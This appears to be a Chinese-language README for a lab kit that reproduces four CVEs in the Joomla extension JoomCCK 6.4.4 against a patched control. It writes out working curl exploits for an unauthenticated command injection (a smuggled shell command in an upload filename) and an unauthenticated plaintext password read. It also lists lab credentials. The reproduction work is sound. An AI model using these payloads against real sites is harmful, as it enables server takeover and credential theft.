# JoomCCK 6.4.4 漏洞复现交付（CVE-2026-154683 / CVE-2026-154650 / CVE-2026-154684 / CVE-2026-154685）

本目录是 Joomla 扩展 **JoomCCK 1.0–6.4.4** 四条公告的唯一 canonical 可复现环境 + 证据（产品/版本
JoomCCK 6.4.4，共 4 条 CVE）。结论一览：

- **CVE-2026-154683 —— PASS**：Audio 字段转换方法未认证 OS 命令注入（CVSS 9.3 CRITICAL / CWE-78）
- **CVE-2026-154650 —— PASS**：elements 字段布局缺失授权检查，未认证访客可读 Password 字段明文（CWE-862）
- **CVE-2026-154684 —— UNVERIFIED**：付费 Extended 包的 Multi-level select / Geo 字段未认证 SQL 注入
- **CVE-2026-154685 —— UNVERIFIED**：付费 Extended 包的 Register 字段用户组选择提权

后两条判 **UNVERIFIED** 的原因相同：它们依赖**付费的 JoomCCK Extended 字段包**，官方免费
`com_joomcck_v6.4.4_j4.zip` 里没有 `geo` / `multilevelselect` / `register` 字段类，实测分发器在字段类
查找处即返回 `AJAX_FIELDNOTFOUND`，字段方法与 SQL/注册逻辑不可达（详见各自报告）。每条的结论写在
`REPORT-<ID>.md`，本文件只做导航。

## 目录

| 路径 | 说明 |
|---|---|
| `MANIFEST.json` | 交付契约（镜像 tag/digest、外部 tar sha256/字节数、瘦身审计、4 条 CVE 结论、nonce、pcap） |
| `REPORT-CVE-2026-154683.md` | Audio 字段未认证命令注入 —— **PASS**（含对照、边界） |
| `REPORT-CVE-2026-154650.md` | elements 字段布局未授权读取 Password 字段明文 —— **PASS** |
| `REPORT-CVE-2026-154684.md` | Multi-level select / Geo 字段未认证 SQL 注入 —— **UNVERIFIED** |
| `REPORT-CVE-2026-154685.md` | Register 字段用户组选择提权 —— **UNVERIFIED** |
| `poc/cve-2026-154683.py` | 154683 的独立 PoC（末行 `REPRO_VERDICT: PASS ...`） |
| `poc/cve-2026-154650.py` | 154650 的独立 PoC（末行 `REPRO_VERDICT: PASS ...`） |
| `poc/cve-2026-154684.py` | 154684 的尝试性 PoC（末行 `REPRO_VERDICT: UNVERIFIED ...`） |
| `poc/cve-2026-154685.py` | 154685 的尝试性 PoC（末行 `REPRO_VERDICT: UNVERIFIED ...`） |
| `evidence/CVE-2026-154683.pcap` | 96 帧真实抓包（含本次 nonce 与命令输出回显） |
| `evidence/CVE-2026-154650.pcap` | 84 帧真实抓包（含本次 nonce 与泄露出的明文） |
| `evidence/SHA256SUMS`、`evidence/MAP.tsv` | 证据校验和 / 抓包溯源（两条 pcap 的并集） |
| `docs/CVE-2026-154683-nvd-candidates.md` | 154683 自动扩展检索（NVD/CVE.org）的候选记录 |

> 交付目录内**不含任何 tar**。镜像 tar 位于交付目录之外：`docker_tar/joomcck_6.4.4_r2.tar`。

## 镜像与外部 tar

- tar（位于交付目录外，勿复制进交付目录；没有伴生 `.tar.sha256`，校验和以 `MANIFEST.json` 为准）：
  - 路径：`docker_tar/joomcck_6.4.4_r2.tar`（相对 `/home/wsl/chat`）
  - 大小：**222,465,640 字节**
  - sha256：`1e0f49afb15bf2df76bb9df85cba60d98ab3bc1ad75f594c89119a36a40cbdda`
  - 格式：xz 压缩的 docker-archive（`xz -dc` 解开后是 docker load 可读的 tar）
  ```bash
  sha256sum docker_tar/joomcck_6.4.4_r2.tar   # 应为 1e0f49afb15bf2df76bb9df85cba60d98ab3bc1ad75f594c89119a36a40cbdda
  stat -c%s docker_tar/joomcck_6.4.4_r2.tar   # 应为 222465640
  xz -dc docker_tar/joomcck_6.4.4_r2.tar | docker load   # 或 docker load -i docker_tar/joomcck_6.4.4_r2.tar
  docker image inspect joomcck:6.4.4-r2 --format '{{.Id}} {{.Size}} {{.RepoTags}}'
  ```
- 镜像 tag 为 `joomcck:6.4.4-r2`，digest
  `sha256:9c4d47b2c73516e54eafb31f81789b928240e15ef700b26676fa7c1bc6f0d2a8`，
  `docker image inspect .Size` = **1257593823** 字节（约 1.26 GB；导入后实测）。
- 瘦身审计（`MANIFEST.json` 的 `image.slimming`，profile `repro-rebuild`）：before 1656161792 字节 →
  after 1257593823 字节，方法为 flatten/export-import 单层 + xz 压缩 docker-archive，
  `verified_digest` 即上面的最终 digest。全部 4 条 CVE 都在该最终 digest 上重新验证过
  （`verified_on` 均为最终 digest）。
- 内容：`debian:bookworm-slim` + apache2 2.4.72 + PHP 8.2（mod_php）+ MariaDB 10.11 + Joomla 5.4.12，
  官方免费包 `com_joomcck_v6.4.4_j4.zip`（**未改动**）与 `com_joomcck_v6.4.5_j4.zip`（修复版对照，
  sha256 见报告 §8）。数据库（MariaDB datadir）随镜像落盘，无需外部 DB。
  - 数据库种子（两份库 `joomla` / `joomla_fixed` 相同）是超集结构：
    - 基础镜像自带：Audio 字段 id=1（`field_type=audio`，section 1 / type 1，`params.command=ffmpeg`，
      convert 开启）与 `/var/www/html/logs` 目录（CVE-2026-154683 的前置条件）；
    - 叠加种子：`Vault Password`（`passwd`，字段 id=2，`allow_view=Registered`，
      `secret_word=JoomCCK-LabSecret-2026`）与公开记录 id=1（`Vault Entry`，其密码字段值加密存放，
      明文 `LAB-SECRET-PW-9f4c2a7e`，对应 CVE-2026-154650）；以及 3 行 Extended 字段类型空壳字段
      （id=3/4/5：`multilevelselect`/`geo`/`register`，仅供 154684 / 154685 的 PoC 演示「字段类不存在」）。
- 两个站点（同一镜像、两个 Apache 监听）：

  | 容器端口 | DocumentRoot | JoomCCK | 用途 |
  |---|---|---|---|
  | 80 | `/var/www/html` | **6.4.4** | 受害目标（Audio id=1 / Password id=2 + 记录 id=1 / 空壳 id=3/4/5） |
  | 8080 | `/var/www/html-fixed` | **6.4.5** | 修复版对照（同一条请求应被拒） |

- 启动（建议只绑 127.0.0.1；端口可自选）：
  ```bash
  docker run -d --name joomcck-lab -p 127.0.0.1:18380:80 -p 127.0.0.1:18381:8080 joomcck:6.4.4-r2
  docker port joomcck-lab        # 若用 -P，端口每次重新分配，必须用 docker port 现查
  ```
  启动后约 5–10 秒才可用（entrypoint 先起 MariaDB 并等就绪，再起 Apache）。容器内不申请任何特权，
  不需要 `--privileged` / `--network host` / 额外 `--cap-add`。
- 默认凭据（实验用，**弱口令**，请勿原样用于任何对外环境）：
  - Joomla 超级管理员：`admin` / `JoomlaAdmin#2026`（后台 `/administrator/`）
  - 数据库：库 `joomla`（对照站 `joomla_fixed`），用户 `joomla` / `JoomlaLab2026`（仅 127.0.0.1）
  - 站点名：`JoomCCK Lab`（对照站 `JoomCCK Lab (patched 6.4.5)`）

## 一键验证

> 154683 的 PoC 默认对照端口是 18181，须用 18180/18181；其余三条的 PoC 默认对照端口是 18381，
> 须用 18380/18381。两个端口组可同时起（不同容器）。

```bash
# 1) 服务可用（两个站点首页 200）—— 以 18380/18381 为例
docker run -d --name joomcck-lab -p 127.0.0.1:18380:80 -p 127.0.0.1:18381:8080 joomcck:6.4.4-r2
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18380/index.php     # 200
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18381/index.php     # 200
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18380/administrator/ # 200

# 2) CVE-2026-154683 未认证命令注入（需 18180=6.4.4 受害 / 18181=6.4.5 对照）
#    docker run -d --name joomcck-154683 -p 127.0.0.1:18180:80 -p 127.0.0.1:18181:8080 joomcck:6.4.4-r2
curl -s --noproxy '*' \
  "http://127.0.0.1:18180/index.php?option=com_joomcck&task=ajax.field_call&field_id=1&func=onConvert&field=audio" \
  --data-urlencode 'file[upload_name]=0_a";echo HELLO;id;#.mp3'
#   -> {"success":1,"result":1}
curl -s --noproxy '*' http://127.0.0.1:18180/logs/convertion_out.txt
#   -> HELLO
#      uid=33(www-data) gid=33(www-data) groups=33(www-data)
curl -s --noproxy '*' \
  "http://127.0.0.1:18181/index.php?option=com_joomcck&task=ajax.field_call&field_id=1&func=onConvert&field=audio" \
  --data-urlencode 'file[upload_name]=0_a";echo HELLO;id;#.mp3'
#   -> {"success":0,"error":"You don't have permission to access this. ..."}   (6.4.5 对照)

# 3) CVE-2026-154650 未授权读取 Password 字段明文（18380=6.4.4 / 18381=6.4.5）
curl -s --noproxy '*' \
  'http://127.0.0.1:18380/index.php?option=com_joomcck&view=elements&layout=field&id=2&func=_md5_decrypt&record=1&section_id=1' \
  | grep -o 'LAB-SECRET-PW-9f4c2a7e'
#   -> LAB-SECRET-PW-9f4c2a7e
curl -s --noproxy '*' \
  'http://127.0.0.1:18380/index.php?option=com_joomcck&task=ajax.field_call&field_id=2&func=_md5_decrypt&record_id=1'
#   -> {"success":1,"result":"LAB-SECRET-PW-9f4c2a7e"}
curl -s --noproxy '*' 'http://127.0.0.1:18380/index.php?option=com_joomcck&view=record&id=1&section_id=1' \
  | grep -c 'LAB-SECRET-PW-9f4c2a7e'        # -> 0（匿名访客在正常记录页看不到该字段）
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  'http://127.0.0.1:18381/index.php?option=com_joomcck&view=elements&layout=field&id=2&func=_md5_decrypt&record=1&section_id=1'
#   -> 404（6.4.5 对照）

# 4) CVE-2026-154684 / 154685（UNVERIFIED）：免费包没有 Extended 字段类
curl -s --noproxy '*' 'http://127.0.0.1:18380/index.php?option=com_joomcck&task=ajax.field_call&field_id=3&func=getList'
#   -> {"success":0,"error":"AJAX_FIELDNOTFOUND3"}   (multilevelselect)
curl -s --noproxy '*' 'http://127.0.0.1:18380/index.php?option=com_joomcck&task=ajax.field_call&field_id=4&func=getList'
#   -> {"success":0,"error":"AJAX_FIELDNOTFOUND4"}   (geo)
curl -s --noproxy '*' 'http://127.0.0.1:18380/index.php?option=com_joomcck&task=ajax.field_call&field_id=5&func=getInput'
#   -> {"success":0,"error":"AJAX_FIELDNOTFOUND5"}   (register)
curl -s --noproxy '*' 'http://127.0.0.1:18381/index.php?option=com_joomcck&task=ajax.field_call&field_id=3&func=getList'
#   -> {"success":0,"error":"Field not found"}        (6.4.5 对照)
```

带 nonce 绑定与抓包的严格复现（在交付目录里跑；需要本机 `dumpcap`；`KIT` = 插件 kit 目录）：

```bash
KIT=<plugin-root>/kit

# CVE-2026-154683（容器须绑 127.0.0.1:18180:80、127.0.0.1:18181:8080）
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-154683.py --cve CVE-2026-154683 \
    --target http://127.0.0.1:18180 \
    --capture-filter "tcp port 18180 or tcp port 18181" --iface lo \
    --project . --update-manifest --force
#  -> REPRO_VERIFY: PASS

# CVE-2026-154650（容器须绑 127.0.0.1:18380:80、127.0.0.1:18381:8080）
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-154650.py --cve CVE-2026-154650 \
    --target http://127.0.0.1:18380 \
    --capture-filter "tcp port 18380 or tcp port 18381" --iface lo \
    --project . --update-manifest --force
#  -> REPRO_VERIFY: PASS

# 两条 UNVERIFIED 的 PoC（不需要抓包；退出码 4）
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-154684.py --cve CVE-2026-154684 \
    --target http://127.0.0.1:18380 --project . --update-manifest --timeout 120
#  -> REPRO_VERIFY: UNVERIFIED
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-154685.py --cve CVE-2026-154685 \
    --target http://127.0.0.1:18380 --project . --update-manifest --timeout 120
#  -> REPRO_VERIFY: UNVERIFIED
```

PoC 单独运行也可以：
```bash
REPRO_NONCE=<你的 nonce> python3 poc/cve-2026-154683.py --target http://127.0.0.1:18180 --control http://127.0.0.1:18181
REPRO_NONCE=<你的 nonce> python3 poc/cve-2026-154650.py --target http://127.0.0.1:18380 --control http://127.0.0.1:18381
python3 poc/cve-2026-154684.py --target http://127.0.0.1:18380 --control http://127.0.0.1:18381
python3 poc/cve-2026-154685.py --target http://127.0.0.1:18380 --control http://127.0.0.1:18381
```

## 已知现象（不是坏了）

- 容器启动需要 5–10 秒（MariaDB 先起）；`HEALTHCHECK` 20 秒后才稳定。首访 Joomla 首页可能略慢。
- `/` 返回的是 Joomla 首页（站点名 `JoomCCK Lab`，`<title>Home</title>`）。
- `GET /logs/convertion_out.txt` 在第一次触发前是 **404**；触发后才有内容（这是正常的，证据里
  154683 的对照 A 先跑了一次普通文件名，把日志建成了 0 字节文件）。
- 触发请求里的文件名 `0_a";echo <nonce>;id;#.mp3` 故意以 `0_` 开头：JoomCCK 用
  `explode('_', $name)[0]` 作为 `date()` 的时间戳，非数字在 PHP 8 下会 TypeError。
- 转换日志 `/var/www/html/logs/convertion_err.txt` 里会有 ffmpeg 的 “No such file or directory”，
  那是 `-i` 指向被 `"` 截断后的路径（`…/uploads/mp3/1970-01/0_a`）导致的，属于预期。
- `/var/www/html/logs` 与 `/var/www/html/uploads` 是镜像构建时建好的（属主 `www-data`）。
  **没有 `logs/` 目录时 `proc_open()` 会直接失败、154683 不触发**（详见其报告 §2）。
- `view=elements&layout=field` 在 6.4.4 上返回的是整页 HTML（Joomla 模板包裹），明文出现在 `<main>` 里；
  在 6.4.5 上同一请求是 HTTP 404 的 Joomla 错误页（`FieldDispatch` 判 `_md5_decrypt` 方法不可调用）。
- `task=ajax.field_call` 请求**不要加 `format=json`**：加了会被 Joomla 路由成
  `Invalid controller: name='ajax', format='json'`；不带 `format` 才会进 `JoomcckControllerAjax`。
- 6.4.4 的 `_md5_decrypt` 返回明文依赖字段 `params.secret_word` 非空（本环境设为
  `JoomCCK-LabSecret-2026`）；空 secret_word 在 Joomla 5 下会因 `getValue('config.secret')` 不存在抛错。
- 6.4.5 的 Password 字段在 Joomla 4/5 下改用 `$app->get('secret')` 取站点 secret；本环境字段有
  secret_word，所以两版都用同一个 secret_word 解密（这也是 6.4.5 对照能正常工作的原因）。
- 字段 id=1（Audio）来自基础镜像自带的旧种子，与 154650/154684/154685 无关；id=3/4/5 是 Extended
  类型空壳行。
- 两个站点共用同一个 MariaDB 实例（库 `joomla` / `joomla_fixed`）。
- 镜像里**没有** JoomCCK **Extended**（付费扩展包）：Multi-level select / Geo / Register 等字段的
  PHP 类不在免费包内，这就是 154684 / 154685 判 UNVERIFIED 的原因。
- `evidence/MAP.tsv` 的 `nonce` 列是 `capture-pcap.sh start` 自己生成的抓包标签 nonce，与
  `repro-verify.sh` 传给 PoC 的 nonce（`MANIFEST.json` 的 `nonce`）不是同一个；两者以各自字段为准。

## 安全声明

- 镜像里的口令（`admin` / `JoomlaAdmin#2026`、DB `JoomlaLab2026`）是**实验弱口令**，没有任何加固。
- 这是一个**故意存在未认证命令注入与未授权信息泄露**的靶场镜像：**严禁**把 80 / 8080 端口暴露到
  公网或不可信网络；建议按上面的命令只绑定 `127.0.0.1`，用完 `docker rm -f <容器名>`。
- 默认不要用 `docker run -P`（它会发布到宿主所有接口）。

## 边界：这个环境不展示什么

- 只证明了 JoomCCK **6.4.4 免费包**在 Joomla 5.4.12 + PHP 8.2 + MariaDB 上：
  - 声明过 Audio 字段（convert 开启）且存在 `logs/` 目录的站点可被未认证命令注入（154683，6.4.5 被拒）；
  - 配置了 Password 字段（`allow_view=Registered`，secret_word 非空）并有一条含密文记录的站点，
    匿名访客可通过 `view=elements&layout=field`（以及 `task=ajax.field_call`）读出该记录的密码明文
    （154650，6.4.5 被拒）。
- **没有复现** CVE-2026-154684 / CVE-2026-154685：它们属于付费 JoomCCK Extended 字段包，官方免费
  6.4.4 / 6.4.5 发布包里没有 `geo` / `multilevelselect` / `register` 字段类（zip 条目清单与实测
  `AJAX_FIELDNOTFOUND` 均可复核）。
- 没有验证 Joomla 4.x 站点、PHP 其它版本、`task=field.call` 入口、其它字段类型的方法链、未发布/受限
  记录、真机/公网/WAF 场景；154683 的 NVD/CVE.org 扩展检索只生成候选文档
  （`docs/CVE-2026-154683-nvd-candidates.md`，9 条候选因 `version-mismatch` 全部跳过）。
- 详见四份报告的 §2（前置条件）与 §7（没测/边界）。

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-154683 | PASS | 96 | evidence/CVE-2026-154683.pcap | poc/cve-2026-154683.py | REPORT-CVE-2026-154683.md | unauth POST /index.php?option=com_joomcck&task=ajax.field_call&field_id=1&func=onConvert&field=audio with file[upload_name]=0_a";echo <nonce>;id;#.mp3 executed as www-data: /logs/convertion_out.txt now contains the nonce and uid=33(www-data); benign-name control ran nothing and patched 6.4.5 answered '{"success":0,"error":"You don\'t have permission to access th' without executing |
| CVE-2026-154650 | PASS | 84 | evidence/CVE-2026-154650.pcap | poc/cve-2026-154650.py | REPORT-CVE-2026-154650.md | unauth GET /index.php?option=com_joomcck&view=elements&layout=field&id=2&func=_md5_decrypt&record=1 returns HTTP 200 and prints the plaintext Password-field value LAB-SECRET-PW-9f4c2a7e (field allow_view=Registered; guest record page hides it); task=ajax.field_call&func=_md5_decrypt&record_id=1 also returns {"success":1,"result":"LAB-SECRET-PW-9f4c2a7e"}; patched 6.4.5 answers HTTP 404 without the marker and success=0 on ajax |
| CVE-2026-154684 | UNVERIFIED | - | - | poc/cve-2026-154684.py | REPORT-CVE-2026-154684.md | not reproducible on the free JoomCCK 6.4.4 package: field rows for the paid Extended types multilevelselect (id=3) and geo (id=4) were seeded, but every unauth call to task=ajax.field_call and view=elements&layout=field returns the dispatcher's 'AJAX_FIELDNOTFOUND' error (the class file components/com_joomcck/fields/<type>/<type>.php is absent from com_joomcck_v6.4.4_j4.zip; 6.4.5 control answers 'Field not found'), so no Multi-level select / Geo field method (and no SQL query) is ever reached |
| CVE-2026-154685 | UNVERIFIED | - | - | poc/cve-2026-154685.py | REPORT-CVE-2026-154685.md | not reproducible on the free JoomCCK 6.4.4 package: a field row for the paid Extended type register (id=5) was seeded, but every unauth call to task=ajax.field_call and view=elements&layout=field returns 'AJAX_FIELDNOTFOUND' (the class file components/com_joomcck/fields/register/register.php is absent from com_joomcck_v6.4.4_j4.zip; 6.4.5 control answers 'Field not found'), so the Register field's account-creation/user-group code is never reached (paid Extended package required) |

总计 4 条：PASS=2 FAIL=0 UNVERIFIED=2
<!-- STATUS:END -->
